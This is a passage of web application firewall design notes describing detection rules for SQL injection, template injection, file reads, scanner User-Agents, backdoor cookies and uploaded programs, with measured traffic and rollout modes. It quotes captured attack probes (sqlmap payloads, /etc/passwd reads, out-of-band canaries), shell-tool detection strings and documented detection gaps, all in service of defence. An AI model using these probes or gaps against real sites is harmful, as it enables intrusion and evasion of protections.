     the boolean tail `=0+0+0+1`.
   - **309 `rule_sqli_blind_lexical`** (`WAF_SQLI_LEXICAL`, `block`):
     real primitives that also collide
     case-insensitively with legit code: `benchmark(`, `extractvalue(`
     (camelCase `extractValue(`), `updatexml(`, `floor(rand(` (valid PHP),
     `randomblob(`, and `or sleep(` / `and sleep(` / `,sleep(` / `(sleep(`.
     Kept separate so this word-colliding set could ship observe-only first.
3. Tokens match a whitespace/`+`-collapsed string, so a form-urlencoded space
   (`+` or `%20`) still hits the spaced tokens.

Tests: cfm-edge's `modules/cfm_waf/tests` (`body.rs`; `fixtures/body_cfm.tsv` holds the captured
payloads and the FP negatives).

### Rule 319 `rule_sqli_union_variant` (`WAF_SQLI_UNION_VARIANT`, `block`, ban held)

301 catches `union select` only when the keywords are adjacent after the
`+`/whitespace collapse. 319 matches
`union<mid>select` for `mid` ∈ {` all `, ` distinct `, `(`, ``, `all`,
`distinct`} on the same comment-stripped, collapsed string: `union all
select`, `union distinct select`, `union(select`, `union/**/select` (collapses
to `unionselect`), `union/**/all/**/select`. Same value-terminator guard as
301: `union` must follow a value break (`[%d'"%)]`) or an operand keyword
(`null` / `true` / `false`), so prose like "credit union all selected" does
not fire.

**Mode.** Shipped `logonly` (2026-07-08), promoted to `challenge` and then
`challenge_v2` (2026-09-23) on pure sqlmap-style attack traffic, and to
`block` (2026-12-01) after a 7-day read of the 8 nodes: 449 hits from 438 IPs,
all sqlmap's `UNION ALL SELECT '<32 random>'-- <tag>` from the residential-proxy
scanner, no false positive. The ban is held (`RULE_319 = 0`: one request per
home IP), so it runs in the late group (`docs/waf-autoblock-design.md`).

**FP sources to watch** (from review): a camelCase identifier whose value
quote is the terminator (`{"widget":"unionSelect"}` / `unionAllSelect`); SQL
tutorial or DBA-forum content about the keyword; relational-algebra notation
(`(R1)union(select…)`); a technical search box (`?q=PostgreSQL 12 union all
select …`). If they show up, drop the empty- / `all`- / `distinct`-collapsed
camelCase branches (the FP-prone ones) rather than living with the noise.

**Not covered:** a backtick identifier break (`` `col`union all select ``, `` ` `` is not in the
shared terminator class); asymmetric single-side comments (`union/**/all
select`) and `union all(select`; a value-leading `?p=union all select…` (only
`=` before `union`), a deliberate miss to avoid noun-phrase FPs, as in 301.
None is a new block-path hole: 301 still blocks the adjacent form.

### Rule 334 `rule_sqli_shape` (`WAF_SQLI_SHAPE`, `block`, ban held) — SQLi shapes past the value-break guard

**Why (fleet sweep, 2026-12-21).** 301 / 319 fire on `union` only after a
value break (a digit, quote or paren). sqlmap appends its UNION probe to the
parameter's own value, and when that value ends in a letter or `=`, the probe
reaches the origin: `act=viewCat UNION ALL SELECT NULL,'<32 random>'-- x`,
`srsltid=AfmBO…xTd2I UNION ALL SELECT '<random>',NULL-- x`,
`fn=<base64>= UNION ALL SELECT …` (319 blocks the same payload when a quote
comes first). PhpRegexScanner/1.0 sends `xxl+union+all+select+exp(1),exp(1),…`.
The same scanner's PostgreSQL / Oracle / MSSQL probes
(`AND 6520=CAST((CHR(113)||CHR(106)…`, `IN (SELECT (CHAR(113)+CHAR(118)…`),
its `AND (261465987=261465987'` tautology, `ORDER BY 1-- -` after a letter,
and `/*!50000eXtracTvalUe/**4**/*/(` (the `/**4**/` comments hide
`extractvalue(` from 309) passed too. Most of it comes from the
residential-proxy pool 301 / 309 / 319 already see (one Greek home IP per
request).

**Measured.** The five shapes, as a Python mirror of the detector, over every
edge access log the 8 nodes still kept (live and rotated, path + query):
9 597 matches; 231 reached the origin; every match was an attack (sqlmap
or PhpRegexScanner), none a legitimate request. BlazeHTTP corpus
(`make waf-corpus`): 1 attack, 0 of 33 219 benign samples.

| tag | matches | reached the origin |
|---|---|---|
| `UNION_OPERAND` | 5 989 | 180 |
| `CHR_CONCAT` | 1 277 | 14 |
| `NUM_TAUTOLOGY` | 1 912 | 7 |
| `ORDER_BY_DASH` | 410 | 28 |
| `EXEC_COMMENT` | 9 | 2 |
| `SLEEP_SPACE` (added the same day, second read) | 26 | 19 |

**What it matches** (path + query only; the body carries
SQL consoles and code snippets):
- `UNION_OPERAND`: `union [all|distinct] [(] select` (also comment-collapsed,
  `unionselect`) whose select list opens with a SQL operand (`null`, a quoted
  string, a number, `0x…`, `@@var`, or a call such as `exp(1)`) closed by `,`,
  `)`, `&`, `#`, `--` or the end, whatever precedes `union`. The closed operand
  is what keeps prose out ("credit union all selected", "union select board",
  "the union select 1st team").
- `CHR_CONCAT`: `chr(N)||chr(N)` / `char(N)+char(N)`, read on the raw scan
  string, where `+` is kept.
- `EXEC_COMMENT`: a MySQL executable comment `/*!` / `/*M!` followed by a
  word.
- `NUM_TAUTOLOGY`: `and|or [(]N=N` with the same number of 3+ digits on both
  sides, closed like SQL (a quote, paren, `&`, `#`, `-`, the end, or a keyword
  glued on). `and 100=100 percent` (a space, then a word) does not count.
- `ORDER_BY_DASH`: `order by N-- -`, sqlmap's column count with its `-- -`
  comment, after any value (301's probe needs a value break).
- `SLEEP_SPACE`: `and|or|select [(] sleep (N)` with a space before the
  paren (`test' AND SLEEP (3) -- `, `(SELECT SLEEP (3))x`). 309's tokens are
  `sleep(`, so the spaced form passed, in a pretty-URL path
  (`/search/<term>`) as in the query. All 26 came from one scan of one site
  on mars; 19 were answered.

**Cost.** Each tag runs only after a plain find has seen its keyword; at most
16 `union`s per request are read (each reads ahead to its `&`), and the test
pins adversarial inputs (thousands of unclosed `union select '`, long digit
and separator runs) to well under a second for five rounds.

**Mode.** `block` since 2026-12-29 with the ban held (`RULE_334 = 0`): of 320
distinct requests in the kept logs none was a visitor's, and some of the
scanner's addresses pass the challenge. `challenge_v2` since 2026-12-22, logonly
for the day before. Burn-in read, 24 h on the 8 nodes: 57 hits as the headline
and 86 more behind 319's block, all attacks, 0 legitimate. It is
recorded last, see "Where 334, 335 and 336 run" below. Keep the
ban held, as 319's: the scanner's IPs are shared Greek homes (a real visitor on
the same address the same day was seen on 2026-12-21).

**Not covered:** Acunetix's `'nvOpzp; AND 1=1 OR (<'">…` (a `;` before `and`)
and anything in a POST body. (`/search/test' AND SLEEP(3)-- ` in a path is
309's, blocked; the spaced `SLEEP (3)` is `SLEEP_SPACE`.) Tests:
cfm-edge's `modules/cfm_waf/tests/body.rs`.

### Probe markers (335) and scanner User-Agents (336) — `WAF_PROBE`, `WAF_SCANNER_UA`, `block`, bans held

**Why (fleet sweep, 2026-12-21).** The same sweep ran the engine over
probes the access logs showed reaching the origin and found these caught by
no rule:
- Acunetix's out-of-band canaries (`&nslookup+hit<id>.bxss.me&`,
  `/\xfs.bxss.me?<host>`): 1 747 requests on one shop on earth, from about
  1 500 addresses, almost all answered; nuclei / interactsh `oast.*` hosts in
  `src=` / `url=` / `goto=` (bitrix open redirect to `interact.sh` on
  speedhost, answered).
- template-injection arithmetic read back by the scanner:
  `prev_url=…gad_campaignid={{27084*27084}}` (282 on one store on titan, 43
  addresses), Supsystic contact form `first_name={{41540*41887}}`,
  PhpRegexScanner's `{{1.3591409142295225*2.0}}` glued to a filter value, and
  the WordPress sidebar probe `echo CALC42_$((6*7))` (answered 200 on virgo
  and speedhost).
- Vite dev-server file reads (`/@fs/etc/passwd`, `/@fsC:/Windows/win.ini`,
  `/@fs/.env`, `/@id/__vite-browser-external:…`; CVE-2025-30208 and
  successors): 187 answered 200 on speedhost (WordPress soft 404s).
- an absolute file with no `../`: `DownloadFileHandler.ashx?file=C:\Windows\win.ini`
  (Go-http-client, on every node; 38 answered 200 on speedhost),
  `template=/etc/passwd`, `language=/etc/passwd`, `url=file:///etc/passwd`.
  103 / 304 confirm a traversal by its `../`, so none of these was one.
- User-Agents rule 201 does not name: `Mozlila/5.0 (… Bulid/NRD90M …) …
  Moblie Safari`, the webshell hunt for `/images/images/cache.php`,
  `/cgi-bin/…/cache.php`, `/moddofuns.php`, `/filefuns.php` on every node;
  `nemesiis-bulk/3.0 (CVE-…)`, `bissa-nemesiis/1.0`, `nemesiis-go/1.0`
  (ASP.NET `/(X(A))/…` and `a"b.aspx` probes); `PhpRegexScanner/1.0`.

**Measured.** The final shapes, as a Python mirror, over every edge access
log the 8 nodes kept (live and rotated):

| rule:tag | matches | answered by the origin | addresses | legitimate |
|---|---|---|---|---|
| 335 `OAST` | 1 820 | 1 729 | ~1 500 | 0 |
| 335 `SSTI_ARITH` | 357 | 304 | ~70 | 0 |
| 335 `LFI_ABS` | 421 | 112 | ~210 | 0 |
| 335 `VITE_FS` | 1 066 | 205 | ~100 | 0 |
| 336 `UA_MOZLILA` | 79 209 | 20 537 | ~940 | 0 |
| 336 `UA_NEMESIIS` | 5 127 | 591 | ~700 | 0 |
| 336 `UA_PHPREGEXSCANNER` | 434 | 113 | ~190 | 0 |

(Addresses are summed per node.) BlazeHTTP corpus (`make waf-corpus`): 335
caught 8 attacks and 0 of 33 219 benign samples (336 reads only the
User-Agent, which the corpus does not vary). `Mozlila/` loaded at most 4 static files per
node in three days: it is not a browser. `Bulid/` was measured and dropped:
real Huawei browsers send `Bulid/HUAWEI…` and load pages and their assets
like people (2 298 static files on titan alone).

**What it matches.** 335 (path + query):
- `VITE_FS`: `/@fs/` anywhere in the path, `/@fs<drive>:`, or a path that
  starts `/@id/__vite`. A handle such as `/@fsociety` or `/@john/…` is not
  one.
- `OAST`: one of `bxss.me`, `oast.{pro,live,site,online,fun,me}`,
  `interact.sh`, `interactsh.com`, `burpcollaborator.net`, `oastify.com`,
  `dnslog.cn`, `ceye.io`, `requestrepo.com`, `pingb.in`, `xss.ht`, not run
  into a longer label on either side (`notbxss.me`, `interact.shop` are not
  canaries).
- `SSTI_ARITH`: `{{N*N}}`, `{{N*'N'}}`, `${N*N}`, `#{N*N}`, `<%= N*N %>`,
  `$((N*N))` with two numbers. An unexpanded tag that multiplies no two
  numbers (`{{site_source_name}}`, `{{qty*2}}`) is not one.
- `LFI_ABS`: in the query alone, `/etc/passwd`, `/etc/shadow`,
  `/proc/self/environ|cmdline` or `[c:]\windows\win.ini` right after `=`,
  `&`, `,`, `;`, a space or `file://`. `/var/www/etc/passwd` and
  `/etc/passwd-guide` are not.

336: the lowercased User-Agent contains `mozlila/`,
`nemesiis` or `phpregexscanner`.

**Cost.** Plain finds; each canary suffix is looked at no more than 16 times
per request, and the `file://` check reads a 16-byte window. The test pins
adversarial inputs (thousands of near-canaries, unclosed `{{`, `//etc/passwd`
runs) to well under a second for five rounds.

**Mode.** 336 and 335's `VITE_FS` / `LFI_ABS` are `block` since 2026-12-29, bans
held (~12,900 and ~1,400 distinct requests in the kept logs, no visitor); they were
`challenge_v2` since 2026-12-22, after 24 h logonly on the 8 nodes with 0
legitimate hits: `VITE_FS` 566, `LFI_ABS` 31, `Mozlila/` 1 924, `nemesiis` 83
(`PhpRegexScanner` 12, all behind 334). 335's `OAST` (369 hits) and
`SSTI_ARITH` (137) stay `logonly` at ANY mode (`modes` in
`configs/cfm-waf.rules`): a scanner leaves those markers in links (a filter, a
`prev_url`) that a real crawler then follows, and 136 of the 137
`SSTI_ARITH` hits were Meta's crawler on one shop. `LFI_ABS` is read before
them, so a marker next to a file read does not take its block away. The bans
stay held: part of it comes through the same residential-proxy pool as the
SQLi of rule 334.

**Where 334, 335 and 336 run.** Last, after every other rule. They
block; on a node that keeps one at a challenge, the first hit of a tier owns the headline, and for a client that already solved a
challenge a high-risk family (`WAF_WEBSHELL`, `WAF_BACKDOOR`, …) is refused, the rest is only logged. These three families
are not high-risk. (Until cfm-edge's engine 25 the headline's family alone decided, so recorded earlier they would have
turned a webshell-path hit on the same request into a log line.) Behind a block they
are listed in `also_rule_ids`.

**Not covered:** a canary host written as an IP or a private OAST server, a
template expression that is not a product of two numbers (445 and 446), an absolute file
in a POST body. Tests: cfm-edge's `modules/cfm_waf/tests/query.rs`, and
`scripts/tests/cfm_waf_engine_alone_test.lua` for the tiers.

### Template engines made to run code (445, 446) — `WAF_SSTI`, `WAF_SSTI_BODY`, `logonly`

Since 2026-12-29. The labelled corpora had said that no rule knows the kind, but for `SSTI_ARITH`'s log line.

- **445** `rule_template_injection`, `WAF_SSTI:EXPR`: in the path or the query, `%XX` decoded twice.
- **446** `rule_template_injection_body`, `WAF_SSTI_BODY:EXPR`, a family of its own so that a hit of 445 does not keep it out of the log: in the first 32 KB of a POST body: a form's text decoded, a
  multipart form's text fields, or a JSON, XML or text body, JSON's `\u` escapes undone. No uploaded file, and not on the installer and
  code-editor endpoints. Apart, because a visitor's query never has one and an administrator's form may.

It wants an expression (`{{ }}`, `{% %}`, `${ }`, `#{ }`, `*{ }`, `<% %>`, `<# >`, `#set(`, a Smarty `{…}`) **and** in it what
runs code or reaches what does:

| Engines | Such as |
|---|---|
| Twig, Smarty | a `filter` / `map` / `sort` / `reduce` given a function that runs code, `_self.env`, `{php}`, `{system('…')}`, `{$smarty.version}` |
| Jinja, Mako | `__globals__`, `__class__` and their like, `config.items()`, `.popen(`, <code>&#124;attr(</code> |
| FreeMarker, Velocity, Spring's EL | `freemarker.template`, `?new(`, `T(java.…)`, `getRuntime(`, `.forName(` |
| ERB, Handlebars and others | `system(` or a backtick right behind `<%=`, `constructor.constructor`, `child_process` |
| server-side includes | `<!--#exec`, `#printenv`, an `#include` of `/etc/…` |
| 446 only | a product of two numbers, `{{7*7}}`, which in the query is 335's |

A template by itself is none: `{{ user.name }}`, `{% for i in config.items %}`, Elementor's `{{WRAPPER}}`, a script's
`${config[key]}` or `{exec(s){…}}`, bash's `$((60*60))`, classic ASP's `<!--#include file="../a.asp"-->`, a Java stack trace, PHP's
`printf('<%s>')` next to `__CLASS__`, a script's `function run(){exec("bold")}`. What an editor of templates may well send and is one: `{$smarty.version}`,
an old page's `<!--#echo var=…-->`, a sum such as `{{ 24*7 }}`.

**Measured** over a week of access logs of five nodes, before it was written into the file: 66 requests of one scanner
(Jinja, Twig, FreeMarker, Spring) and nothing else. **Bodies are logged nowhere**, so read 446's hits first: who saves
templates or code in an admin page (a theme editor, a mail template) may send such words. It is recorded last, so it takes
no other rule's headline (445 and 446 both). Tests: cfm-edge's `modules/cfm_waf/tests/templates.rs`.

**605 reads the path too** since then, tag `CRLF_PATH`, `logonly` at any mode and recorded last as well: a line end and a
response's header in the path. No match in the same logs.

### A path in a field (105) — `WAF_TRAVERSAL_FIELD`, `logonly`

Since 2026-12-31. 101 reads the path and the query. `rule_traversal_field` reads each field of a POSTed form, each value of a JSON body, and each
cookie, decoded once as PHP does. The whole value has to be a path: no space, quote, bracket, comma or markup in it, so a text or a
stylesheet that names `../../a.png` is none.

| `WAF_TRAVERSAL_FIELD:` | The value |
|---|---|
| `FILE`, `COOKIE_FILE` | climbs at least once, and names a file of settings or of the system (`wp-config`, `configuration.php`, `.env`, `/etc/passwd`, …) |
| `ABS` | the absolute path of `/etc/passwd`, `/etc/shadow`, `/proc/self/…` or a `wp-config.php` |
| `CLIMB`, `COOKIE_CLIMB` | climbs twice or more in a row, to a name that begins with a letter (`../../x`; an empty date such as `../../2026` is none), and is no `http(s):` URL |

The first of `FILE`, `ABS`, `CLIMB`, then the cookies'. It is recorded behind every other rule, so it never heads a request that another one refused, but it is logged next to it: for its burn-in count the hits without a block.
**Will be hits though nobody attacks:** a file manager, a page builder or a backup plugin that sends relative paths of its own (`../../../assets/x.png` alone in a field).

### A body that no POST sent (448) — `WAF_BODY_METHOD`, `logonly`

Since 2026-12-31. Many rules on a body are for a POST's. `rule_body_other_method` measures what a step to other methods would mean: where a PUT, PATCH,
DELETE, GET or any other request has a body, cfm-edge asks the rules once more as if a POST had sent it, and logs which would have found something
and had not:

- `WAF_BODY_METHOD:<method>:<ids>`, at most eight ids; the method is `PUT`, `PATCH`, `DELETE`, `GET`, `HEAD`, `OPTIONS` or `OTHER`;
- an evidence line `rule=448 method=… as_post=<id>:<tag>,… len=<bytes>`.

The list is the most there can be: what lets a hit of a rule on a body go by for a POST (on an installer, in `/wp-admin/`, by another rule's hit) is not asked here.

It changes nothing else: no rule it names acts, a request that is blocked already is not asked about, nor is one where the site's owner
switched the WAF off. The rules that count (501, 502, 512) and an excluded rule are not named. The rules that read uploads and whole bodies are asked only
where the edge holds the whole body (under 32 KB). HTTP/2 and HTTP/3 requests without a Content-Length, and chunked ones, are not read.

### An object, or SQL, in a field (340, 341) — `WAF_OBJECT_FIELD`, `WAF_SQLI_SUBQUERY`, `logonly`

Since 2026-12-31. Both read each field of a POSTed form and each value of a JSON body, decoded once as PHP does (cfm-edge `NATIVE-WAF.md`, "Engine 23"); 340 each
cookie too, 341 each argument of the query. They stand behind most rules that block, so a hit is one that those let by.

| Tag | What |
|---|---|
| `WAF_OBJECT_FIELD:BODY`, `COOKIE` | a serialized PHP object (`O:8:"…`, `C:`), alone or inside an array |
| `WAF_OBJECT_FIELD:COOKIE_B64` | a cookie that is one in base64 |
| `WAF_SQLI_SUBQUERY:TABLE` | `(select … from …` a table of users, options, customers or settings, or `information_schema` |
| `WAF_SQLI_SUBQUERY:EXISTS`, `CASE` | `and exists(select …`; `case when … then … end` behind an operator |
| `WAF_SQLI_SUBQUERY:PREPARE` | a statement of its own behind a `;`: `;prepare … from …;execute …`, `;execute immediate …` |
| `WAF_SQLI_SUBQUERY:CHAR` | a string read letter by letter: `ascii(substr(…`, `substr((select …` |

**Will be hits though nobody attacks:** a database plugin or an import that sends SQL or objects of its own; an article about SQL; software that keeps an object in a cookie.

### A backdoor's cookie, a program uploaded (449, 450, 451) — all `logonly`

Since 2026-12-31. Three steps of one attack that no rule read: a shell that takes its orders from a cookie, and a root exploit in Python or as
an ELF file that a file manager puts beside it.

**449, `rule_cookie_command`, `WAF_COOKIE_COMMAND:<tag>`.** Looks through the `Cookie` header of any request, as it was sent. The name of the
cookie says nothing, for each backdoor has its own; the value does. One tag is told, the first of these in this order (of `COUNT` and `FUNC`, one at the header's end before all):

| Tag | In the header |
|---|---|
| `COUNT` | a cookie whose value is `array2` to `array40`: a family wants the number of cookies among them (`array11`) |
| `FUNC`, `B64_FUNC` | a cookie whose value begins with the name of a PHP function (`shell_exec`, `gzinflate`, `base64_`, …) or is `eval`, `assert`, `popen` or a piece (`64_`, `create_`, `e_function`); or begins with such a name in base64. `system`, `function`, `decode` and `base` do not count: themes and settings use them |
| `PHP` | `<?php`, `$_POST[` and its like, a call of `shell_exec(`, `base64_decode(` and their like, `eval($`, `assert($` |
| `HEX_PHP`, `HEX_SHELL` | the same in hex, and `/dev/tcp/`, `/bin/sh`, `/bin/bash`, `wget http`, `curl http` |
| `B64_PHP` | the same in base64, wherever it stands in the value; `<?php`, `eval(`, `assert(` and `system(` where the value begins. `$_GET[` only in one place of three, for its letters stand in Laravel's cookies by chance |
| `B64B64_PHP`, `B64B64_SHELL` | in base64 twice: `<?php`, `eval(`, `assert(`, `system(` where the value begins; `base64_decode`, `shell_exec(`, `gzinflate(`, `$_POST[`, `$_REQUEST[`; `/dev/tcp/`, `/bin/bash`, `wget http`, `curl http` |
| `SHELL`, `B64_SHELL` | `/dev/tcp/`, `/bin/sh `, `/bin/bash `, `wget http`, `curl http`, `python -c`, `python3 -c`, `chmod +x`, `uname -a`, `/etc/passwd` |

A hit is first of all **a site to look at**: whoever sends such a cookie expects the shell to be there. **Not covered:** a value that is XORed with a
key (several published backdoors do, and nothing tells it from a session), one with its letters as `%xx`, base64 in the URL's alphabet, a function's name cut
where none of the pieces above is left (`crea` and `te_function`). The hit does not say which cookie it was, nor is its value in any log. Samples: Sucuri's
"Assemble the Cookies" (2020) and the family with `array11`, reported again in 2025.

**It undoes no encoding, on purpose.** Every visitor has cookies. A draft that decoded each one took the engine from 7.6 to 16.7 µs on a shop's page and from 23
to 79 µs with 2.8 KB of cookies; this one looks for the words as base64 writes them, and takes 9.5 and 34 µs.

**450, `rule_upload_program`, `WAF_UPLOAD_PROGRAM:<tag>`.** A file part of a multipart POST that is `ELF` or `SCRIPT` (`#!` and an interpreter in any folder that ends in `bin/`) by its first bytes,
whatever its name, or else by its name: `NAME_PY` (`.py`, `.pyc`, `.pyw`, `.pyz`), `NAME_SO` (`.so`, `.ko`), `NAME_SH` (`.bash`, `.zsh`, `.ksh`), `NAME_RB`, `NAME_ELF` (`.elf`,
`.run`, `.appimage`). 401 blocks `.sh`, `.pl`, `.cgi` and `.exe`. **Not covered:** a file inside an archive, one that begins past the first 32 KB of the body, one sent in
pieces (each piece but the first has no such start), a name with a version or a dot behind it (`a.so.1`, `x.py.`).

**451, `rule_script_field`, `WAF_SCRIPT_FIELD:<tag>`.** The same file saved through a form's field or a JSON body, as elFinder's `cmd=put` does: `SCRIPT` where the value begins with `#!` and
an interpreter, `B64_SCRIPT` where it is base64 of something that begins with `#!/usr/`, `#!/bin/` or `#!/opt/`, `B64_ELF`. **Not covered:** a script further down in a text, one past the first 32 KB of the
body, a Python file without a `#!` line, a `data:` URI, a body that is the script itself.

All three are recorded behind the blocks, so they are logged next to one, **but by number alone**: `also_rule_ids` has no tags. An upload through a known shell is 410's or 413's line with 450 in
that list, and what was uploaded is in the node's `body_facts.log` (its extension and class). The tag is there only where nothing else hit.

As every rule that only logs, a hit keeps that answer out of the page cache: whoever has a cookie that 449 hits for good (an address with `curl https` in it) gets each page from the origin.

**451 stands last in `configs/cfm-waf.rules`, on purpose.** The rules on arguments spend one budget, in the file's order. In front of 10049, which blocks, it could leave that one unread on a form of 16,000 empty
fields, and 614 then challenged a request that nothing had hit. A new rule on arguments that only logs goes behind those that block. Tests: cfm-edge's `modules/cfm_waf/tests/programs.rs`.

### A visitor who makes himself an administrator (452, 453) — `WAF_GUEST_ROLE`, `WAF_GUEST_OPTION`, `logonly`

Since 2026-12-31. Registration and form plugins for WordPress keep having the same hole: the role of the new account is taken from the request (User Registration CVE-2026-1492 and
CVE-2025-2563, Essential Addons CVE-2026-18039, JetFormBuilder CVE-2026-119481, ACF Extended CVE-2025-14533, Ultimate Member CVE-2023-3460). So these are for what is sent, whatever the plugin.

| Reason | What |
|---|---|
| `WAF_GUEST_ROLE:ADMIN`, `STAFF` | a field whose name has `role` in it, or one of ACF's, with the value `administrator`, or `shop_manager`. Not `editor`: job and contact forms have it too |
| `WAF_GUEST_ROLE:TITLE` | the same with a capital letter: some plugins take it, but it is also what people write as their job |
| `WAF_GUEST_ROLE:PACKED` | the same inside a value that is JSON or a form of its own |
| `WAF_GUEST_ROLE:PACKED_VALUE` | the role as the `value` of a packed list of fields, where the field's name stands apart: also a login by the name `administrator` |
| `WAF_GUEST_ROLE:SIGNED`, `TOOL` | the same with an `Authorization` header or a WooCommerce webhook's signature; from MainWP or with a WooCommerce key. The owner's own tools: never to block |
| `WAF_GUEST_OPTION:CAPS`, `LEVEL` | `…[administrator]`, `…[manage_options]`, `…_user_level` as the name of a field |
| `WAF_GUEST_OPTION:OPTION` | `users_can_register` or `default_role` as the name of a field |

**A site's own administrator is not meant**: who adds a user, changes a role or saves the settings in WordPress does not hit, nor who has to log in again on the way to the list of
administrators. Both want a sign of WordPress in the request (a path, or a field's name), for Drupal, Laravel's panels and others have a role `administrator` too. The rules are a net for
what is sent to every site, no proof that one is safe: the plugin has to be updated all the same.

### SQL injection in one field, read alone (454) — `WAF_SQLI_FIELD`, `logonly`

Since 2027-01-01, with cfm-edge's engine 25; an older cfm-edge leaves the rule out. The words of 301 (`WORDS`), 319 (`UNION`) and 309 (`BLIND`; `CALL` those that a script may have too), looked for in each field alone as a
program gets it: of the query, a form, multipart with its file names, JSON, JSON inside a field, and of a body of any other type piece by piece. It speaks only where something in the request looks like a comment.

Logonly although those three block: a page saved in an editor is full of such marks, and nobody knows how much SQL and prose about it stands in what is saved. Read who sends the hits before a step up, and `CALL` last.

### A PHP file in a folder of data (447) — `WAF_PHP_DIR`, `logonly`

Since 2026-12-29. A backdoor that came in through a plugin's hole is put where a site keeps its files and is run by its address. Its name
says nothing (`about.php`, `x7f.php`); the folder does. `rule_php_in_data_dir` reads the path only, as nginx decoded it, in any case, and
wants a `.php`, `.php<N>`, `.phtm[l]`, `.pht` or `.phar` in it, also with a path behind (`x.php/a.css`):

| `WAF_PHP_DIR:` | Folder |
|---|---|
| `UPLOADS` | `wp-content/uploads/` |
| `CACHE` | `wp-content/cache/`, but for Autoptimize's `autoptimize/…/autoptimize_<hash>.php` |
| `MU_PLUGINS` | `wp-content/mu-plugins/` |
| `CONTENT_DATA` | `wp-content/` `languages/`, `upgrade/`, `fonts/`, `gallery/`, `blogs.dir/`, `backup…/`, `wflogs/`, `litespeed/` and their like |
| `CONTENT` | a file of `wp-content/` itself, but for WebP Converter's `webpc-passthru.php` |
| `INCLUDES` | `wp-includes/`, but for the editor's `js/tinymce/wp-tinymce.php` |
| `ADMIN` | `wp-admin/` `css/`, `js/`, `images/`, `includes/`, `maint/`, but for WordPress's `maint/repair.php` |
| `WELL_KNOWN` | `.well-known/` |
| `SITE_DIR` | at the site's root: `images/`, `tmp/`, `files/`, `uploads/`, `logs/`, `backup/` and their like, Drupal's `sites/<x>/files/` |

WordPress's folders count at any depth, a site in a folder being one too. Behind a script at the root (`/index.php/wp-content/…`) nothing
counts: that script runs, and the rest is its text. cPanel's web disk is left out, by its host. The scripts let through are so only
where no folder above them has a dot in its name.

**The tag** is the first of the table whose folder stands anywhere in the path: `/images/x.php/wp-content/uploads/` is `UPLOADS`. A
client can so choose a tag above its own, never one below. A step up by tag therefore goes in the table's order, or what is added
behind a script would undo it.

**Left out on purpose:** plugins and themes (scripts are called there all day), Joomla's `/media/` and `/cache/` (`…css.php`,
`js-<hash>.php`), `/img/`, and the names of `SITE_DIR` further down.

**Measured** before it was written, on 8 nodes: about 349 000 such requests in 3.5 to 7 days, 86 % of them refused already by other rules
or a ban, at least 7 % challenged, and up to 25 000 at the origin. In a month of logs, of the files that do exist there, visitors ran
three kinds: Autoptimize's, WebP Converter's, and on two sites images named `resizeme-<n>.php` in `uploads/`. The last will be hits;
before a step up the site gets an exclude. The labelled corpora, against the CFM before it: no answer changed (its logonly hits: none).

**Will be hits though nobody attacks**, not seen in those logs: every page of a site that lives in a folder of `SITE_DIR` (a copy in
`/temp/`, a shop unpacked to `/upload/`), and at the root Moodle's `/backup/*.php` and `/files/index.php`. So `SITE_DIR` wants a read of
its own before a step up. On cPanel's ports, a file of such a name opened in the File Manager.

**Reading it.** One push per client, folder and minute. It stands behind every other hit of the request, those that only log too (612 for
one, whose window is an hour): there it is a number in `also_rule_ids`, and the folder is read from the address.

**Not covered:** a file dropped in the docroot, a plugin or a theme, or one that carries a name let through in its own folder; a shell
that another script includes; a `.inc`, which some servers run as PHP; `x.php.jpg`, which Apache runs where PHP is set by `AddHandler`. It stops a file from being run, not from being written.

A family of its own: `WAF_WEBSHELL` is armed, and this says where a file is, not what it is. It is recorded last, so it takes no other
rule's headline, and beside a block it stands in `also_rule_ids`. Tests: cfm-edge's `modules/cfm_waf/tests/places.rs`.

### Cloudflare with no client (337) — `WAF_CF_NOCLIENT`, `logonly`

**Why (fleet scan, 2026-12-15..21, 8 nodes).** A site proxied by Cloudflare
names its visitor in `CF-Connecting-IP`; the realip module then makes that
the client. A Cloudflare **Worker's own subrequest** (anyone's Worker,
fetching any host directly) arrives from a Cloudflare address with **no**
such header, or with the Workers placeholder `2a06:98c0:3600::103`. The scan
found ~94 400 requests of the first kind and ~14 600 of the second, from up
to ~6 300 Cloudflare addresses per node and aimed at 700–6 200 vhosts per
node, with random browser User-Agents, growing (one node ~3k/day to 12.4k on
2026-12-21). About 65% asked for `/.git/HEAD` / `/.git/config` (rule 104 has
blocked them since 2026-12-21), ~4 200 for `/wp-admin/install.php?step=1`
with the URL as the User-Agent. Mixed in: real services hosted on Workers
(feed readers, uptime monitors, mail image proxies, SSL checkers). Nothing
can ban the source: it is a Cloudflare address (the sink refuses a
trusted-proxy ban, `ignored_trusted_proxy`, and the edge ban store would
take every visitor of every Cloudflare site with it), and a per-IP counter
dilutes across thousands of them. So the WAF's 403 is what is left, and
337 measures first.

**What it matches.** Last, after every rule:
- `NOCLIENT`: the TCP peer is in the edge's trusted-proxy ranges and realip
  named no client (no `CF-Connecting-IP`, or a value it would not take);
- `WORKER`: realip took the client from the header (the peer is trusted)
  and it is the placeholder `2a06:98c0:3600::103`;
- `CF_CLIENT`: the same, and the client named is another Cloudflare address;
- `:CFW` appended when the request also carries a `CF-Worker` header (the
  Cloudflare zone running the Worker; never its value in the tag).

The Cloudflare ranges are **the edge's own** `/etc/cfm-edge/trusted_proxies.conf`
(`set_real_ip_from` lines; the daemon reads it every 2 minutes and cfm-edge has it of the daemon, `cfm_tables.addr`),
never a second list. An unreadable or empty file is unknown: no hit. A
direct client sending its own `CF-Connecting-IP` / `CF-Worker` is never a
hit (realip did not trust its peer).

**Placement.** Recorded last, so behind a block (the `.git` probes, 104) it
rides `also_rule_ids`, and it is the headline (and the push) only when
nothing else hit. When it is the only rule that matched (or with 531), the request is pushed and
logged but served as a clean one (`cfm.lua`: no logonly `X-CFM-Action`, the
Site Cache micro tier stays open): it says who sent the request, not what it
carries, and the micro cache is what absorbs the scan's `/` fetches and the
Worker-hosted feed readers. A vhost exclude of 337 and a site owner's WAF switch
(`critical_only`) drop it like any rule.

**CF-Worker, logged.** The edge access log carries `cfw="$http_cf_worker"`
(the last field; as sent, so trust it only when `peer=` is a Cloudflare
address), and when 337 matched the WAF push carries `cf_worker`, which the
daemon keeps only as a hostname (`[a-z0-9._-]`, at most 253 bytes) in
`cfm.waf.log` and the `waf_trigger` history payload. It is what an abuse
report to Cloudflare names.

**Reading it.** `waf_rule_detail` 337 / `security_activity rule=337`
(headline) and `also_matches` (behind 104 and others); the access log for
the whole volume (`peer=` Cloudflare, `cf=""` or the placeholder, `cfw=`).
Before anything stricter (a challenge on `NOCLIENT` for HTML pages would hit
the Worker-hosted feed readers and monitors), measure which `cfw=` zones and
